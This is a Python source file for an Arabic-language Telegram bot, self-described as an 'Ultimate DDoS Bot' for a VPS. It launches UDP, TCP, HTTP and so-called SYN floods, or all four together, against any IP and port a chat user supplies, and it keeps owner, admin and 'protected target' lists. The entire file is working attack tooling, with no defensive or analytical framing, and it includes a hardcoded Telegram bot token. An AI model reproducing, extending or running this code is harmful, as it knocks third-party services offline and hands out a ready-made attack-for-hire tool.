#!/usr/bin/env python3
"""
Ultimate DDoS Bot - نسخة VPS الاحترافية
"""

import json
import os
import time
import threading
import socket
import random
import requests
from datetime import datetime

# ================= التكوينات =================
BOT_TOKEN = "5015362234:AAEwog9fBznOWjYTg-nOh7Scvsuxdx1YED8"
API_URL = f"https://api.telegram.org/bot{BOT_TOKEN}/"

ADMIN_FILE = "admins.json"
PROTECTED_FILE = "protected.json"
LAST_UPDATE_FILE = "last_update.txt"

active_attacks = {}
protected_targets = []
owners = ["5020835732"]  # ايدي المطور
admins = []
last_update_id = 0

# ================= دوال أساسية =================
def load_data():
    global owners, admins, protected_targets, last_update_id
    try:
        with open(ADMIN_FILE, 'r') as f:
            data = json.load(f)
            owners = data.get("owners", owners)
            admins = data.get("admins", [])
    except:
        pass
    
    try:
        with open(PROTECTED_FILE, 'r') as f:
            protected_targets = json.load(f)
    except:
        protected_targets = []
    
    try:
        with open(LAST_UPDATE_FILE, 'r') as f:
            last_update_id = int(f.read())
    except:
        last_update_id = 0

def save_data():
    with open(ADMIN_FILE, 'w') as f:
        json.dump({"owners": owners, "admins": admins}, f)
    with open(PROTECTED_FILE, 'w') as f:
        json.dump(protected_targets, f)

def save_last_update(update_id):
    with open(LAST_UPDATE_FILE, 'w') as f:
        f.write(str(update_id))

def send_message(chat_id, text, parse_mode=None):
    try:
        data = {"chat_id": chat_id, "text": text}
        if parse_mode:
            data["parse_mode"] = parse_mode
        requests.post(API_URL + "sendMessage", json=data, timeout=5)
    except:
        pass

def is_owner(user_id):
    return str(user_id) in owners

def is_admin(user_id):
    return str(user_id) in admins or is_owner(user_id)

# ================= الهجمات القوية (للسيرفر) =================

def udp_flood(host, port, duration, attack_id):
    """UDP Flood - قوي جداً"""
    try:
        # 20 سوكيت متوازي
        sockets = []
        for i in range(20):
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sockets.append(sock)
        
        # حزم ضخمة
        packets = [random._urandom(65500) for _ in range(10)]
        
        end_time = time.time() + duration
        
        while time.time() < end_time and attack_id in active_attacks:
            for sock in sockets:
                for pkt in packets:
                    try:
                        sock.sendto(pkt, (host, port))
                    except:
                        pass
            time.sleep(0.0001)
        
        for sock in sockets:
            sock.close()
    except:
        pass
    finally:
        if attack_id in active_attacks:
            del active_attacks[attack_id]

def tcp_flood(host, port, duration, attack_id):
    """TCP Flood - اتصالات وهمية"""
    try:
        end_time = time.time() + duration
        
        def worker():
            while time.time() < end_time and attack_id in active_attacks:
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(0.1)
                    sock.connect((host, port))
                    sock.send(b"X" * 10240)
                    sock.close()
                except:
                    pass
        
        # 100 ثريد متوازي
        threads = []
        for i in range(100):
            t = threading.Thread(target=worker)
            t.daemon = True
            t.start()
            threads.append(t)
        
        for t in threads:
            t.join(timeout=duration)
    except:
        pass
    finally:
        if attack_id in active_attacks:
            del active_attacks[attack_id]

def http_flood(host, port, duration, attack_id):
    """HTTP Flood - ضغط على الويب"""
    try:
        end_time = time.time() + duration
        paths = ['/', '/index', '/api', '/admin', '/login', '/wp-admin']
        
        def worker():
            while time.time() < end_time and attack_id in active_attacks:
                for path in paths:
                    try:
                        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        sock.settimeout(0.5)
                        sock.connect((host, port))
                        req = f"GET {path} HTTP/1.1\r\nHost: {host}\r\n\r\n"
                        sock.send(req.encode() * 10)
                        sock.close()
                    except:
                        pass
        
        threads = []
        for i in range(50):
            t = threading.Thread(target=worker)
            t.daemon = True
            t.start()
            threads.append(t)
    except:
        pass
    finally:
        if attack_id in active_attacks:
            del active_attacks[attack_id]

def syn_flood(host, port, duration, attack_id):
    """SYN Flood - يعلق الراوترات"""
    try:
        end_time = time.time() + duration
        
        def worker():
            while time.time() < end_time and attack_id in active_attacks:
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(0.1)
                    sock.connect((host, port))
                    sock.send(b"SYN" * 1000)
                    sock.close()
                except:
                    pass
        
        threads = []
        for i in range(150):
            t = threading.Thread(target=worker)
            t.daemon = True
            t.start()
            threads.append(t)
    except:
        pass
    finally:
        if attack_id in active_attacks:
            del active_attacks[attack_id]

def all_attacks(host, port, duration, attack_id):
    """جميع الهجمات معاً"""
    threads = [
        threading.Thread(target=udp_flood, args=(host, port, duration, attack_id)),
        threading.Thread(target=tcp_flood, args=(host, port, duration, attack_id)),
        threading.Thread(target=http_flood, args=(host, port, duration, attack_id)),
        threading.Thread(target=syn_flood, args=(host, port, duration, attack_id))
    ]
    for t in threads:
        t.daemon = True
        t.start()

def start_attack(chat_id, host, port, duration, method, username):
    attack_id = f"{int(time.time())}_{chat_id}"
    
    active_attacks[attack_id] = {
        'host': host,
        'port': port,
        'method': method,
        'end': time.time() + duration
    }
    
    msg = f"🔥 **{method} هجوم**\n🎯 {host}:{port}\n⏱️ {duration} ثانية\n👤 {username}"
    send_message(chat_id, msg, "Markdown")
    
    if method == "UDP":
        threading.Thread(target=udp_flood, args=(host, port, duration, attack_id)).start()
    elif method == "TCP":
        threading.Thread(target=tcp_flood, args=(host, port, duration, attack_id)).start()
    elif method == "HTTP":
        threading.Thread(target=http_flood, args=(host, port, duration, attack_id)).start()
    elif method == "SYN":
        threading.Thread(target=syn_flood, args=(host, port, duration, attack_id)).start()
    else:
        threading.Thread(target=all_attacks, args=(host, port, duration, attack_id)).start()
    
    def end():
        time.sleep(duration)
        if attack_id in active_attacks:
            del active_attacks[attack_id]
        send_message(chat_id, f"✅ انتهى الهجوم على {host}:{port}")
    
    threading.Thread(target=end).start()

def handle_message(message):
    global last_update_id
    chat_id = message.get('chat', {}).get('id')
    user_id = str(message.get('from', {}).get('id'))
    text = message.get('text', '')
    username = message.get('from', {}).get('username', 'مستخدم')
    
    if not chat_id:
        return
    
    if text.startswith('/start'):
        send_message(chat_id, 
            "🔥 **بوت الهجوم VPS** 🔥\n\n"
            "**الأوامر:**\n"
            "`UDP IP PORT TIME`\n`TCP IP PORT TIME`\n"
            "`HTTP IP PORT TIME`\n`SYN IP PORT TIME`\n"
            "`ALL IP PORT TIME` - جميع الهجمات\n\n"
            "**مثال:** `UDP 1.1.1.1 80 60`\n\n"
            "**أوامر المطور:**\n`/add_admin` `/add_owner` `/dad`", "Markdown")
        return
    
    if text.startswith('/add_owner') and is_owner(user_id):
        parts = text.split()
        if len(parts) == 2:
            owners.append(parts[1])
            save_data()
            send_message(chat_id, f"✅ تم اضافة {parts[1]}")
        return
    
    if text.startswith('/dad') and is_owner(user_id):
        parts = text.split()
        if len(parts) == 3:
            target = f"{parts[1]}:{parts[2]}"
            if target not in protected_targets:
                protected_targets.append(target)
                save_data()
                send_message(chat_id, f"✅ تم حماية {target}")
        return
    
    if text.startswith('/active'):
        if active_attacks:
            msg = "💥 هجمات نشطة:\n"
            for aid, data in active_attacks.items():
                remaining = int(data['end'] - time.time())
                if remaining > 0:
                    msg += f"🎯 {data['host']}:{data['port']} | {remaining}ث\n"
            send_message(chat_id, msg)
        else:
            send_message(chat_id, "✅ لا توجد هجمات")
        return
    
    # معالجة الهجوم
    parts = text.split()
    if len(parts) == 4:
        method, host, port_str, time_str = parts
        method = method.upper()
        
        if method not in ['UDP', 'TCP', 'HTTP', 'SYN', 'ALL']:
            send_message(chat_id, "❌ طرق خاطئة")
            return
        
        try:
            port = int(port_str)
            duration = min(int(time_str), 300)
            if not (1 <= port <= 65535):
                raise ValueError
        except:
            send_message(chat_id, "⚠️ خطأ في المنفذ أو الوقت")
            return
        
        target = f"{host}:{port}"
        if target in protected_targets:
            send_message(chat_id, f"🛡️ {target} محمي!")
            return
        
        start_attack(chat_id, host, port, duration, method, f"@{username}")

def main():
    global last_update_id
    load_data()
    
    print("="*50)
    print("🔥 بوت VPS شغال - هجمات حقيقية")
    print(f"👑 المطور: {owners}")
    print("="*50)
    
    while True:
        try:
            params = {"timeout": 30, "offset": last_update_id + 1 if last_update_id else None}
            response = requests.get(API_URL + "getUpdates", params=params, timeout=35)
            
            if response.status_code == 200:
                data = response.json()
                if data.get("ok"):
                    for update in data.get("result", []):
                        last_update_id = update.get("update_id")
                        save_last_update(last_update_id)
                        if "message" in update:
                            handle_message(update["message"])
            time.sleep(0.5)
        except Exception as e:
            print(f"خطأ: {e}")
            time.sleep(2)

if __name__ == "__main__":
    main()
